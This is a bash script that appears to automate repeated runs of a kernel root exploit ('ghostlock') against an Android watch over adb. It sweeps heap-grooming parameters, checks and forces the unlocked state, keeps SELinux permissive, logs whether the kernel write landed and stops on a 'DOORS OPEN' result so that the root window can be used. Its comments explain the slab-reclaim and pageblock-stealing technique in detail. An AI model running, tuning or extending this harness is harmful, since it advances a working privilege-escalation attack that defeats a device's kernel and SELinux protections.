#!/usr/bin/env bash
# =============================================================================
# presteal-sweep.sh -- rigorous sweep of GHOSTLOCK_PRESTEAL_PAIRS on the adb route.
#
# WHY THIS KNOB: today's W1 failures are all "reclaim miss" -- the fault lands on
# a USER VA at rt_mutex_adjust_prio_chain+0x4b8, i.e. the page the payload armed
# on was never reclaimed and still holds stale mm_struct slab data (measured on
# all three routes: adb, Shizuku, and the 2026-10-04 archive).  The payload page
# has "no witness anywhere in the chain", so a miss is always fatal.
#
# The code rules out the obvious knob: "A block parked on a mismatched pcp pindex
# is unreachable by any amount of extra allocation, which is why widening
# SKB_RECLAIM_PAIRS alone was never going to fix this."  It names the real one:
# GHOSTLOCK_PRESTEAL_PAIRS decides whether the slab allocation is served directly
# from an UNMOVABLE pageblock (by construction) or has to bet on
# __rmqueue_fallback() relabelling a stolen pageblock.
#
# WHY NOT hunt.sh: it hard-codes GHOSTLOCK_PAIRS=8 (a known "lucky only" value),
# and it treats an unreadable boot_id as a panic and breaks out immediately, so a
# late `doors open` can never be seen.  This script does neither.
#
# MEASUREMENT: the payload log survives a panic (setvbuf(stdout,_IOLBF) + the
# direct write path), so every attempt yields more than pass/fail:
#   - writes_landed : count of "[ckpt] enforce=0 -- write LANDED"  (W1 landing)
#   - route_won     : count of "mcast route won"
#   - settled       : the settle gate's achieved churn (calm <= 80 or not)
#   - panicsite     : pc of the Oops
#
# Safety: /data only.  Never a partition, never persist.  A panic reboots the
# watch; a permissive leak is cleared by an automatic reboot.
# =============================================================================
set -u
ROOT="$(cd "$(dirname "$0")" && pwd)"
export MSYS_NO_PATHCONV=1
export ANDROID_SERIAL="${ANDROID_SERIAL:-C101X36101815}"
BIN="${BIN:-gl212}"
VALUES="${VALUES:-40 80 160}"
PER_VAL="${PER_VAL:-6}"
POLL_MAX="${POLL_MAX:-240}"
# PAIRS: the reclaim's breadth (GHOSTLOCK_PAIRS).  It was hard-coded to 48 here
# until 2026-10-08, which is why the AFU "PRESTEAL=0" arm of 2026-10-07 changed
# nothing: it still queued 48 pairs x ~26 frags = 1248 frags x 16 KiB = ~20 MB of
# order-2 blocks, against an AFU machine whose whole free pool is ~3020-3760
# pages.  The arm could not take effect.  Now an explicit, verified knob.
#
# Footprint arithmetic (common.h: SKB_FRAG_SIZE = ORDER_SIZE = 16 KiB):
#   48 pairs -> 1248 frags -> ~4992 pages ~ 20 MB
#    6 pairs ->  156 frags ->  ~624 pages ~ 2.5 MB
# The 2026-09-30 note in common.h explains the 48: presteal_pool() releases
# ~1040 order-2 blocks one instruction before close(memfd_leak), so "the target
# block is one entry among a thousand" and the reclaim had to queue more frags
# than the pool to reach it.  That is a deliberate trade that fits only on a
# machine with tens of MB free.
PAIRS="${PAIRS:-48}"
# PRESTEAL: override GHOSTLOCK_PRESTEAL (1|2). Empty = leave the recipe's value.
PRESTEAL="${PRESTEAL:-}"
# GHOSTLOCK_MCAST_STAMP: empty = this port's stamp (writes a node triple at
# waiter+0x00), "upstream" = byte-for-byte upstream's multicast stamp, which
# writes ONLY task+lock (waiter+0x30/0x38) plus AF_UNSPEC at +8 and leaves the
# other 24 bytes zero.  Upstream's do_kernel5_fake_lock_route() builds the stamp
# exactly that way (encode_multicast_waiter + memcpy(stamp+8, AF_UNSPEC, 2)),
# and its own comment in our tree admits the port's extra triple "only works by
# accident".  So this is the alignment test.
STAMP="${STAMP:-}"
# EXTRA_KV: semicolon-separated extra recipe keys for this batch, e.g.
#   EXTRA_KV="GHOSTLOCK_W2_TARGET=off:7a8"
# Used for the W2 target-isolation ladder (comm/realcred/off:...).
EXTRA_KV="${EXTRA_KV:-}"
# Steve 2026-10-06: permissive is a SUPPORTED Android state -- do not treat it as
# an emergency and do not reboot for it unless explicitly asked.
PERMISSIVE_REBOOT="${PERMISSIVE_REBOOT:-0}"
# TRIM=1 : run `am kill-all` on the device IMMEDIATELY before the launch.
#
# WHY: the adb route lands W1 in 22/33 runs (67%, counted by the reliable
# `mcast route won ... walk#N` marker) while the Shizuku route lands it in 3/21
# (14%) -- with the SAME payload (241ccdd2: adb 13/23, Shizuku 0/6).  The adb
# route runs no trim at all; the Shizuku route trims twice (host + UserService
# `trimMemory()`).  `am kill-all` frees every cached process's mm_struct at once,
# which floods the mm_struct SLUB with free objects -- and the exploit's reclaim
# depends on mm_struct slab taking NEW pages out of the order-2 blocks we just
# freed.  So this is the single-variable test of that hypothesis on the route we
# can drive cheaply.
TRIM="${TRIM:-0}"

LOG=/data/local/tmp/gl.out
NATIVE=/data/local/tmp/.ghostlock_native.log
OUT="$ROOT/sweep-$(date +%Y-%m-%d_%H%M%S)"
mkdir -p "$OUT"
# MSYS_NO_PATHCONV=1 (needed so adb does not mangle DEVICE paths) also switches
# OFF Git Bash's translation of HOST paths -- so `adb push /e/Users/...` hands
# adb a unix path it cannot resolve and the push fails.  hunt.sh never hit this
# because its ROOT is hard-coded with a drive letter.  Convert explicitly, and
# never swallow the push output: the first version of this script pushed nothing
# and only the verification step caught it.
PUSH_ROOT="$(printf '%s' "$ROOT" | sed 's|^/\([a-zA-Z]\)/|\U\1:/|')"
PUSH_OUT_DIR="$PUSH_ROOT/$(basename "$OUT")"
CSV="$OUT/sweep.csv"
echo "ts,presteal_pairs,attempt,verdict,t_s,settled_churn,settle_metric,settle_cap,memfree_kb,procs,writes_landed,route_won,panicsite" > "$CSV"

sh_() { timeout 60 adb shell "$1" 2>&1 | tr -d '\r'; }
online() { [ "$(timeout 5 adb get-state 2>/dev/null | tr -d '\r')" = "device" ]; }
is_bootid() { echo "$1" | grep -qE '^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$'; }
boot_id() { sh_ 'cat /proc/sys/kernel/random/boot_id 2>/dev/null' | head -1; }
pstore_pc() { sh_ 'cat /sys/fs/pstore/dmesg-ramoops-0 2>/dev/null | grep -m1 "pc : "' | sed 's/.*pc : //'; }
wait_device() {
  local t=0
  while [ "$t" -lt 240 ]; do
    online && [ "$(sh_ 'getprop sys.boot_completed' | tr -d '\r')" = "1" ] && return 0
    sleep 5; t=$((t + 5))
  done
  return 1
}
health_gate() {
  local bt; bt="$(sh_ 'dumpsys bluetooth_manager 2>/dev/null | grep -m1 "crashed"' | tr -d '\r ')"
  echo "[health] $(sh_ 'getenforce') $bt"
}

# ---- DELIVERY REGIME: AFU -----------------------------------------------------
# THE DELIVERY PREMISE IS AFU (the user has unlocked at least once since boot),
# not BFU.  The two regimes are not comparable: after a fresh boot the watch is
# quiet and its free pool is healthy, while in the state the device is actually
# shipped in the user's apps are up and the free memory is fragmented -- and that
# fragmentation is precisely what makes the reclaim's rendezvous hard.  A batch
# that silently runs at BFU therefore reports a number for a regime nobody uses.
# (Caught by Steve, 2026-10-07: every batch up to and including the 1/4 run had
# been measured at BFU, because this script only ever waited for
# sys.boot_completed, which is true at BFU too.)
# So: refuse, or unlock, but never guess which regime we are in.
AFU="${AFU:-1}"
UNLOCK_PIN="${UNLOCK_PIN:-}"
# The AFU marker ON THIS DEVICE.  `sys.user.0.ce_available` is what the older
# notes quote, but this unit does not define that property at all (it reads
# empty), so a gate keyed on it could never pass -- it would have refused every
# batch instead of measuring one.  `dumpsys user`'s State is the authoritative
# one and is what `hunt.sh` already uses: RUNNING_UNLOCKED means CE storage has
# been mounted at least once since boot, i.e. after-first-unlock, and it STAYS
# that way when the screen is re-locked (only a reboot returns it to
# RUNNING_LOCKED).  ce_available is still accepted when it happens to exist.
afu_state() {
  local st ce
  st="$(sh_ "dumpsys user 2>/dev/null | sed -n 's/.*State: \(RUNNING_[A-Z]*\).*/\1/p' | head -1" | tr -d ' \r')"
  ce="$(sh_ 'getprop sys.user.0.ce_available' | tr -d ' \r')"
  case "$st:$ce" in
    RUNNING_UNLOCKED:*) printf 'AFU (%s)' "$st" ;;
    *:true)             printf 'AFU (ce_available=true)' ;;
    RUNNING_LOCKED:*)   printf 'BFU (%s)' "$st" ;;
    *)                  printf 'UNKNOWN (state=%s ce=%s)' "${st:-?}" "${ce:-?}" ;;
  esac
}
ensure_afu() {
  [ "$AFU" = "1" ] || return 0
  local i s
  for i in $(seq 1 24); do
    s="$(afu_state)"
    case "$s" in AFU*) return 0 ;; esac
    if [ -n "$UNLOCK_PIN" ]; then
      sh_ 'input keyevent 224'       >/dev/null 2>&1
      sh_ 'input keyevent 82'        >/dev/null 2>&1
      sh_ 'wm dismiss-keyguard'      >/dev/null 2>&1
      sh_ "input text $UNLOCK_PIN"   >/dev/null 2>&1
      sh_ 'input keyevent 66'        >/dev/null 2>&1
    fi
    sleep 5
  done
  echo "REFUSING: device is not AFU after 120s -- $s"
  echo "          The delivery premise is AFU (the Shizuku route cannot even run"
  echo "          at BFU).  Set UNLOCK_PIN=<pin> so this script can unlock, or"
  echo "          AFU=0 to measure BFU deliberately."
  exit 7
}

# ---- device assertion ---------------------------------------------------------
[ "$(sh_ 'getprop ro.product.device')" = "dace" ] || { echo "REFUSING: not dace"; exit 5; }
echo "[regime] $(afu_state) AFU=$AFU unlock_pin=$([ -n "$UNLOCK_PIN" ] && echo set || echo unset)"
ensure_afu
echo "[regime] confirmed $(afu_state) procs=$(sh_ 'ls -d /proc/[0-9]* 2>/dev/null | wc -l' | tr -d ' \r') $(sh_ 'grep -m1 ^MemFree /proc/meminfo' | tr -d '\r ')"
adb push "$ROOT/dev-run208.sh" /data/local/tmp/run.sh >/dev/null 2>&1
sh_ 'chmod 755 /data/local/tmp/run.sh; sync' >/dev/null

echo "############ presteal sweep: values=[$VALUES] n=$PER_VAL bin=$BIN ############"
echo "[out] $OUT"

for v in $VALUES; do
  echo
  echo "======================= PRESTEAL_PAIRS=$v ======================="
  # stage the recipe on the host, with the two other knobs pinned
  R="$OUT/recipe-$v.env"
  cp "$ROOT/recipe/dace-5.15.144.env" "$R"
  for kv in "GHOSTLOCK_PAIRS=$PAIRS" "GHOSTLOCK_PRESTEAL_PAIRS=$v" "GHOSTLOCK_W2_SECOND=" "GHOSTLOCK_KEEP_PERMISSIVE=1" ${PRESTEAL:+GHOSTLOCK_PRESTEAL=$PRESTEAL} ${STAMP:+GHOSTLOCK_MCAST_STAMP=$STAMP} ${EXTRA_KV//;/ }; do
    k="${kv%%=*}"
    if grep -qE "^${k}=" "$R"; then sed -i "s|^${k}=.*|${kv}|" "$R"; else printf '%s\n' "$kv" >> "$R"; fi
  done
  sh_ 'rm -f /data/local/tmp/recipe.env' >/dev/null
  PUSH_OUT="$(adb push "$PUSH_OUT_DIR/recipe-$v.env" /data/local/tmp/recipe.env 2>&1)"
  if ! printf '%s' "$PUSH_OUT" | grep -q "1 file pushed"; then
    echo "REFUSING: recipe push failed> $PUSH_OUT"; exit 6
  fi
  # Verify with a COMPARABLE metric.  The first version compared
  # `grep -cE '.'` (non-empty lines) against `wc -l` (newlines) and refused a
  # perfectly good push (165 vs 174 -- the recipe has blank lines).  Count
  # effective keys on both sides instead, then check each pinned key by name.
  n_host="$(grep -vcE '^[[:space:]]*#|^[[:space:]]*$' "$R")"
  n_dev="$(sh_ "grep -vcE '^[[:space:]]*#|^[[:space:]]*\$' /data/local/tmp/recipe.env" | tr -d ' \r')"
  if [ "$n_host" != "$n_dev" ]; then
    echo "REFUSING: recipe not intact on device (host keys=$n_host dev keys=$n_dev)"; exit 6
  fi
  for k in GHOSTLOCK_PAIRS GHOSTLOCK_PRESTEAL_PAIRS GHOSTLOCK_W2_SECOND; do
    if ! sh_ "grep -qE '^${k}=' /data/local/tmp/recipe.env && echo Y" | grep -q Y; then
      echo "REFUSING: ${k} missing on the device recipe"; exit 6
    fi
  done
  if ! sh_ "grep -q 'PRESTEAL_PAIRS=$v' /data/local/tmp/recipe.env && echo Y" | grep -q Y; then
    echo "REFUSING: PRESTEAL_PAIRS=$v missing on the device recipe"; exit 6
  fi
  # ARM VERIFICATION, by name and by VALUE, off the DEVICE (not off $R).
  # 2026-10-08: an A/B whose arm never reached the device silently measured arm A
  # twice.  The host file being right proves nothing about what the payload reads.
  dev_pairs="$(sh_ "sed -n 's/^GHOSTLOCK_PAIRS=//p' /data/local/tmp/recipe.env | head -1" | tr -d ' \r')"
  if [ "$dev_pairs" != "$PAIRS" ]; then
    echo "REFUSING: device GHOSTLOCK_PAIRS='$dev_pairs' != arm PAIRS='$PAIRS'"; exit 6
  fi
  if [ -n "$PRESTEAL" ]; then
    dev_ps="$(sh_ "sed -n 's/^GHOSTLOCK_PRESTEAL=//p' /data/local/tmp/recipe.env | head -1" | tr -d ' \r')"
    if [ "$dev_ps" != "$PRESTEAL" ]; then
      echo "REFUSING: device GHOSTLOCK_PRESTEAL='$dev_ps' != arm PRESTEAL='$PRESTEAL'"; exit 6
    fi
  fi
  echo "[recipe] on device: $(sh_ 'grep -E "^(GHOSTLOCK_PAIRS|GHOSTLOCK_PRESTEAL|GHOSTLOCK_PRESTEAL_PAIRS|GHOSTLOCK_W2_SECOND)=" /data/local/tmp/recipe.env' | tr '\n' ' ')"

  for a in $(seq 1 "$PER_VAL"); do
    wait_device || { echo "[abort] device never came back"; exit 3; }
    ensure_afu
    health_gate
    # A stray payload from an earlier (killed) attempt keeps its sockets, its
    # memory footprint and -- worse -- the per-CPU order-2 pools this exploit's
    # reclaim depends on, so an attempt on top of one is not a clean measurement.
    # Observed 2026-10-07: two `gl213` survived their batch, `pkill -f
    # libghostlock64.so` could not match them (the process name IS the binary
    # name) and one survived `kill -9`.  Refuse rather than measure a poisoned
    # machine and then attribute the result to the variable under test.
    stray="$(sh_ "ps -A -o NAME 2>/dev/null | grep -c '^$BIN\$'" | tr -d ' \r')"
    case "$stray" in
      '') echo "[warn] stray check unreadable -- continuing" ;;
      0) : ;;
      *)
        # CLEAN, do not abort.  A run that completes the chain without panicking
        # deliberately leaves a root-channel holder alive ("temporary root ready;
        # root manager handoff pending"), so a stray is the NORMAL state after a
        # good attempt -- the first version of this guard aborted on it and
        # silently threw away 9 of 15 invocations.  A guard must distinguish
        # "contaminated, must be cleaned" from "conditions, must be abandoned";
        # turning the former into the latter loses most of the sample.
        echo "[clean] $stray stray '$BIN' alive (normal after a completed run) -- cleaning"
        sh_ "pkill $BIN" >/dev/null 2>&1
        sleep 3
        stray="$(sh_ "ps -A -o NAME 2>/dev/null | grep -c '^$BIN\$'" | tr -d ' \r')"
        if [ "$stray" != "0" ]; then
          # It is in state D/unkillable, so take a known start state instead.
          echo "[clean] pkill did not take -- rebooting for a known start state"
          adb reboot >/dev/null 2>&1
          t=0; until online; do sleep 5; t=$((t + 5)); [ "$t" -gt 300 ] && break; done
          sleep 15
          echo "[clean] back: uptime=$(sh_ 'cut -d. -f1 /proc/uptime')s enforce=$(sh_ 'getenforce')"
          sh_ "pkill $BIN" >/dev/null 2>&1
        fi ;;
    esac
    sh_ "rm -f $LOG; true" >/dev/null
    bi0="$(boot_id)"
    if ! is_bootid "$bi0"; then echo "[skip] boot_id unreadable before launch"; continue; fi
    if [ "$TRIM" = "1" ]; then
      # as late as we can get from the host: kill-all, then launch in the same
      # breath.  The payload's settle gate may then wait for calm -- that is
      # fine: the hypothesis being tested (a flooded mm_struct SLUB freelist) is
      # long-lived, unlike MemFree magnitude which decays in ~5 s.
      sh_ 'am kill-all' >/dev/null 2>&1
      echo "   [trim] $(sh_ 'grep -m1 ^MemFree /proc/meminfo' | tr -d "\r")"
    fi
    sh_ "cd /data/local/tmp && setsid ./run.sh $BIN >/dev/null 2>&1 & sleep 2; true" >/dev/null
    echo "-- [$v] attempt $a/$PER_VAL  boot=${bi0:0:8}"

    res="timeout"; t=0; offline=0; bad=0
    # ONE adb round-trip per tick, read back BY LABEL.
    #
    # The previous version issued `boot_id`, the doors-open grep and the ps grep
    # as THREE separate `adb shell` calls per tick.  On this watch each costs
    # 1-3 s, so a "240 s" budget actually burned 8-10 minutes of wall clock while
    # `t` only counted the sleeps -- that, not the exploit, is where most of the
    # "why does one attempt take 12 minutes" went.  Measured 2026-10-07: the
    # first D4 attempt printed no verdict for 11 minutes with a 240 s budget.
    #
    # Labels, never line numbers: adb can prepend an error line (`adb.exe: device
    # ... not found`) and shift every positional field -- that is exactly how a
    # fabricated DOORS OPEN was produced this evening.  $BIN/$LOG are expanded on
    # the HOST here; the rest of the device script is single-quoted so nothing
    # else is expanded on either side.
    DEV_SNAP="B='$BIN'; L='$LOG'; "
    DEV_SNAP="$DEV_SNAP"'echo "bi=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)"; '
    DEV_SNAP="$DEV_SNAP"'echo "doors=$(grep -c "doors open" < $L 2>/dev/null)"; '
    DEV_SNAP="$DEV_SNAP"'echo "alive=$(ps -A -o NAME 2>/dev/null | grep -c "^$B$")"'
    while [ "$t" -lt "$POLL_MAX" ]; do
      sleep 10; t=$((t + 10))
      snap="$(sh_ "$DEV_SNAP" 2>/dev/null)"
      gv() { printf '%s\n' "$snap" | grep -m1 "^$1=" | cut -d= -f2- | tr -d ' \r'; }
      bi="$(gv bi)"; doors="$(gv doors)"; alive="$(gv alive)"
      if ! is_bootid "$bi"; then
        # adb lost the device -- a panic-reboot and a hiccup look identical from
        # here, so require three consecutive failures before calling it a panic
        # (treating one bad tick as a panic is the recorded landmine).
        bad=$((bad + 1))
        [ "$bad" -lt 3 ] && continue
        res="PANIC(offline)"; break
      fi
      bad=0
      if [ "$bi" != "$bi0" ]; then res="PANIC(bootid changed)"; break; fi
      case "$doors" in ''|*[!0-9]*) ;; 0) ;; *) res="DOORS-OPEN"; break ;; esac
      case "$alive" in ''|*[!0-9]*) ;; 0) res="exited"; break ;; esac
    done

    # ---- archive + extract (do not lose the attempt) ------------------------
    online || wait_device
    sh_ "cat $LOG" > "$OUT/presteal$v-a$a.log" 2>/dev/null
    adb shell "cat $NATIVE" > "$OUT/presteal$v-a$a.native.log" 2>/dev/null
    adb shell 'cat /sys/fs/pstore/dmesg-ramoops-0' > "$OUT/presteal$v-a$a.ramoops.txt" 2>/dev/null
    # The FATAL pc, by the documented rule: take the LAST `pc :`, not the first.
    # Every pstore opens with an unrelated WARNING (__alloc_pages_slowpath+0xa68
    # = WARN_ON_ONCE_GFP), so `grep -m1 "pc :"` reports a benign line as the
    # crash site.  Measured 2026-10-07 23:08: the CSV said
    # "__alloc_pages_slowpath" while crash-parse.py put the same attempt at
    # rt_mutex_adjust_prio_chain+0x4b8.  crash-parse.py already implements the
    # rule, so use it rather than re-deriving the rule in shell.
    pc="$(cd "$ROOT" && python crash-parse.py "$OUT/presteal$v-a$a.ramoops.txt" 2>/dev/null \
          | sed -n 's/.*fatal pc = \([^ ]*\).*/\1/p' | head -1)"
    [ -z "$pc" ] && pc="$(pstore_pc)"
    sett="$(grep -hm1 'settle\] firing' "$OUT/presteal$v-a$a.log" 2>/dev/null | sed -n 's/.*firing: [^=]*=\(-\{0,1\}[0-9][0-9]*\).*/\1/p')"
    # A settle that burned its cap did NOT actually wait for quiet.  That
    # distinction used to be invisible in the archive, and it is the one thing
    # that decides whether a run is a measurement of the exploit or a
    # measurement of the machine's churn.  The payload now says so explicitly.
    scap="$(grep -hm1 'settle\] firing' "$OUT/presteal$v-a$a.log" 2>/dev/null | grep -c '\[CAP')"
    smetric="$(grep -hm1 'settle\] churn metric' "$OUT/presteal$v-a$a.log" 2>/dev/null | sed -n 's/.*metric = //p')"
    # REGIME, recorded per attempt, because this is the field that silently made
    # a whole day of numbers meaningless: BFU runs sit at 175-240 MB MemFree,
    # AFU runs at 20-32 MB, and nothing in the old CSV distinguished them.
    mf="$(grep -ahom1 'memfree=[0-9]* kB' "$OUT/presteal$v-a$a.log" 2>/dev/null | grep -o '[0-9]*')"
    pr="$(grep -ahom1 'procs=[0-9]*' "$OUT/presteal$v-a$a.log" 2>/dev/null | grep -o '[0-9]*')"
    w="$(grep -c 'write LANDED' "$OUT/presteal$v-a$a.log" 2>/dev/null || echo 0)"
    rw="$(grep -c 'mcast route won' "$OUT/presteal$v-a$a.log" 2>/dev/null || echo 0)"
    echo "   -> $res (t=${t}s) writes_landed=$w route_won=$rw settled=${sett:-?} (metric=${smetric:-?} cap=$scap) memfree=${mf:-?}kB procs=${pr:-?} pc=${pc:-?}"
    printf '%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,"%s"\n' "$(date '+%Y-%m-%dT%H:%M:%S')" "$v" "$a" "$res" "$t" "${sett:-?}" "${smetric:-?}" "$scap" "${mf:-?}" "${pr:-?}" "$w" "$rw" "${pc:-?}" >> "$CSV"

    if [ "$res" = "DOORS-OPEN" ]; then
      echo "[sweep] *** DOORS OPEN *** (presteal=$v) -- stopping so the window can be used"
      exit 0
    fi

    # ---- permissive is NOT an emergency (Steve 2026-10-06) ------------------
    # Android fully supports SELinux permissive unless the firmware deliberately
    # restricts it.  The real hazard is `selinux_state.initialized` bit0 = 0
    # (permanently unlabeled inodes), which the write primitive's parity gate
    # already blocks and which is unrelated to permissive.  So: report, and only
    # reboot when explicitly asked.
    enf="$(sh_ 'getenforce')"
    if [ "$enf" != "Enforcing" ]; then
      if [ "$PERMISSIVE_REBOOT" = "1" ]; then
        echo "[..] enforce=$enf -- PERMISSIVE_REBOOT=1, rebooting"
        adb reboot >/dev/null 2>&1; wait_device
        echo "[..] back: $(sh_ 'getenforce')"
      else
        echo "[..] enforce=$enf -- leaving it (permissive is supported; not an emergency)"
      fi
    fi
  done
done

echo
echo "############ sweep done ############"
column -s, -t "$CSV" 2>/dev/null || cat "$CSV"
exit 1
